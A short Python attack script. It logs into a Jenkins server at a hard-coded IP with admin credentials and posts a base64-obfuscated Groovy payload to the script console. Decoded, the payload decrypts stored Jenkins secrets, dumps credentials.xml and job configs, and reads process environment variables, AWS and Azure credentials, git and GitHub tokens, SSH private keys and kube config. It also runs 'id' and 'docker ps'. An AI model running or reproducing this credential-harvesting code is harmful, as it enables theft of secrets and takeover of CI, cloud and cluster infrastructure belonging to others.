import urllib.request,urllib.parse,http.cookiejar,json,base64
print('MARIA')
B="http://4.205.35.122:8080"
AUTH="Basic "+base64.b64encode(b"admin:4ef2b65c60aa43a29a5f72e2269f4b83").decode()
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.addheaders=[("User-Agent","curl/8.5.0"),("Authorization",AUTH)]
def get(u):
    try:
        x=op.open(urllib.request.Request(u),timeout=60); return x.status,x.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
def post(u,d,hdr={}):
    r=urllib.request.Request(u,data=urllib.parse.urlencode(d).encode(),headers=hdr)
    try:
        x=op.open(r,timeout=240); return x.status,x.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
s,b=get(B+"/crumbIssuer/api/json"); crumb=None; fld=None
try: j=json.loads(b); crumb=j["crumb"]; fld=j["crumbRequestField"]
except Exception: pass
hdr={fld:crumb} if crumb else {}
G=base64.b64decode("ZGVmIGhvbWU9amVua2lucy5tb2RlbC5KZW5raW5zLmluc3RhbmNlLnJvb3REaXIKcHJpbnRsbiAiSE9NRT0iK2hvbWUKdHJ5eyBwcmludGxuICJMSVNUPSIraG9tZS5saXN0KCkuam9pbigiLCIpIH1jYXRjaChlKXt9CmRlZiBkZWM9e3MtPiB0cnl7IHJldHVybiBodWRzb24udXRpbC5TZWNyZXQuZGVjcnlwdChzKSB9Y2F0Y2goZSl7IHJldHVybiAiREVDRVJSOiIrZS50b1N0cmluZygpIH0gfQpkZWYgZHVtcEZpbGU9e2YtPiB0cnl7IGlmKGYuZXhpc3RzKCkpeyBwcmludGxuICI9PT0gRklMRSAiK2Y7IGRlZiB0PWYudGV4dDsgZGVmIG09KHQ9fi8oP3MpPChzZWNyZXR8cGFzc3dvcmR8cGFzc3BocmFzZXxwcml2YXRlS2V5fHNlY3JldFRleHQpPiguKj8pPFwvXDE+Lyk7IG0uZWFjaHsgYWxsLCB0YWcsIHYgLT4gcHJpbnRsbiAiWyIrdGFnKyJdICIrZGVjKHYpIH0gfSB9Y2F0Y2goZSl7cHJpbnRsbiAiRVJSICIrZisiICIrZX0gfQpkdW1wRmlsZShuZXcgRmlsZShob21lLCJjcmVkZW50aWFscy54bWwiKSkKdHJ5eyBuZXcgRmlsZShob21lLCJqb2JzIikuZWFjaERpcnsgZC0+IGR1bXBGaWxlKG5ldyBGaWxlKGQsImNvbmZpZy54bWwiKSkgfSB9Y2F0Y2goZSl7cHJpbnRsbiAiSk9CRElSICIrZX0KZHVtcEZpbGUobmV3IEZpbGUoaG9tZSwiY29uZmlnLnhtbCIpKQpwcmludGxuICI9PT0gSE9TVEVOViI7IHRyeXtwcmludGxuIG5ldyBGaWxlKCcvcHJvYy8xL2Vudmlyb24nKS50ZXh0LnJlcGxhY2UoJ1x1MDAwMCcsJ1xuJyl9Y2F0Y2goZSl7fQpbIi9yb290Ly5hd3MvY3JlZGVudGlhbHMiLCIvcm9vdC8uYXdzL2NvbmZpZyIsIi9ob21lL2plbmtpbnMvLmF3cy9jcmVkZW50aWFscyIsIi9yb290Ly5henVyZS9henVyZVByb2ZpbGUuanNvbiIsIi9yb290Ly5henVyZS9tc2FsX3Rva2VuX2NhY2hlLmpzb24iLCIvcm9vdC8uZ2l0LWNyZWRlbnRpYWxzIiwiL3Jvb3QvLmNvbmZpZy9naC9ob3N0cy55bWwiLCIvcm9vdC8uc3NoL2lkX3JzYSIsIi9yb290Ly5rdWJlL2NvbmZpZyIsIi9ob21lL2plbmtpbnMvLnNzaC9pZF9yc2EiXS5lYWNoeyBwLT4gdHJ5eyBkZWYgZj1uZXcgRmlsZShwKTsgaWYoZi5leGlzdHMoKSl7IHByaW50bG4gIj09PSAiK3A7IHByaW50bG4gZi50ZXh0IH0gfWNhdGNoKGUpe30gfQpwcmludGxuICJJRCI7IHRyeXsgcHJpbnRsbiAoWydpZCddLmV4ZWN1dGUoKS50ZXh0KSB9Y2F0Y2goZSl7fQpwcmludGxuICJET0NLRVIiOyB0cnl7IHByaW50bG4gKFsnZG9ja2VyJywncHMnXS5leGVjdXRlKCkudGV4dCkgfWNhdGNoKGUpe30K").decode()
s,b=post(B+"/scriptText",{"script":G},hdr)
print("SCRIPT",s,len(b))
print(b.decode("utf-8","replace"))
print('END')
